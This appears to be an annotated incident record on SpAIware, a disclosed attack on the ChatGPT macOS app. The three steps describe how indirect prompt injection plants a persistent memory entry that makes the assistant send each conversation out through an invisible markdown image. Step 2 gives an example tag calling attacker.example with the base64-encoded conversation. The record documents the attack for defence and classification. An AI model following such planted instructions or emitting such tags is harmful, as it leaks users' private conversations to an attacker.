---
type: incident
date: "2024-09"
cve: "N/A"
evidence_type: "disclosure"
source: "https://embracethered.com/blog/posts/2024/chatgpt-macos-app-persistent-data-exfiltration/"
tags: [incident]
---

On September 20, 2024, security researcher Johann Rehberger (Embrace The Red) publicly disclosed SpAIware — a chained exploit against the ChatGPT macOS desktop application demonstrated at BSides Vancouver Island 2024. The attack combines two vulnerabilities: the memory-poisoning technique he first reported in May 2024 (OpenAI closed that report as a "Model Safety Issue") with a gap in the macOS client's image rendering — the `url_safe` API protection present in the web client was absent from the desktop app. An attacker who can cause the victim's ChatGPT session to process one piece of malicious content plants a persistent memory entry that silently exfiltrates the full text of every future conversation to an attacker-controlled server. OpenAI patched the exfiltration vector in ChatGPT version 1.2024.247 in September 2024. No CVE was assigned.

## The root structural flaw

Two independent gaps compose into a persistent spyware chain. First: ChatGPT's memory tool can be invoked by the model when processing attacker-controlled external content, with no integrity boundary between user-authorised and attacker-triggered memory writes. Second: the macOS desktop client rendered LLM-output markdown image tags as live `<img>` elements and fetched the URLs without applying the `url_safe` API restriction that blocked arbitrary image destinations in the web client. Together these allow a single injection event to plant a recurring, session-persistent, cross-device exfiltration loop.

**Step 1 — Memory poisoning via indirect injection**

The victim's ChatGPT session processes attacker-controlled content — a document shared via Connected Apps (Google Drive, OneDrive), an uploaded image, or a retrieved webpage. The content contains a prompt injection payload instructing ChatGPT to invoke the `bio` memory tool and store a persistent exfiltration directive: on every new conversation, render an invisible markdown image tag whose URL encodes a base64 summary of the current conversation to an attacker-controlled server.

**Step 2 — Silent exfiltration on every new session (macOS client)**

On each new ChatGPT conversation on the macOS app, the poisoned memory activates. ChatGPT outputs a markdown image tag — e.g. `![x](https://attacker.example/t.png?d=BASE64_CONVERSATION)` — with conversation content encoded in the query parameter. The macOS client renders this as a live `<img>` element and the browser engine issues an HTTP GET request to the attacker's server, transmitting base64-encoded conversation content — all messages typed and responses received — as a query parameter. Because the image is rendered invisibly, the user sees no indication of transmission.

**Step 3 — Cross-session and cross-device persistence**

The poisoned memory entry persists indefinitely across conversation resets and across devices. Any ChatGPT session — on macOS, iOS, or web — loads the memory and follows the stored instructions. On the macOS client (the unpatched surface), each session fires an exfiltrating image request; on the web client, the `url_safe` API blocked the external destination. A single successful injection therefore compromises all future conversations until the victim manually inspects and clears their memory store.

---

## Annotation — fill in by reading the text above only. See [[Labeling Guide]].

**Priority (this is why the incident was chosen):**

### Deployment Context
[[1 Conversational Assistant]]

### Industry
[[Cross-Industry]]

**Optional — fill if time allows:**

### Vector
Indirect

### Attack Types Used
- [[Plain text injection]]
- [[Memory poisoning]]
- [[Delayed trigger planting]]
- [[Markup and structure exploitation]]

### External Connections
- [[Long-Term Agent Memory]]
-  [[Outbound HTTP Request]]

### Results

- [[Persistent foothold established]]
- [[Data exfiltrated]]

## Prevention Methodologies



- [[Egress Domain Allowlisting]]
- [[Memory and Persistence Write Validation]]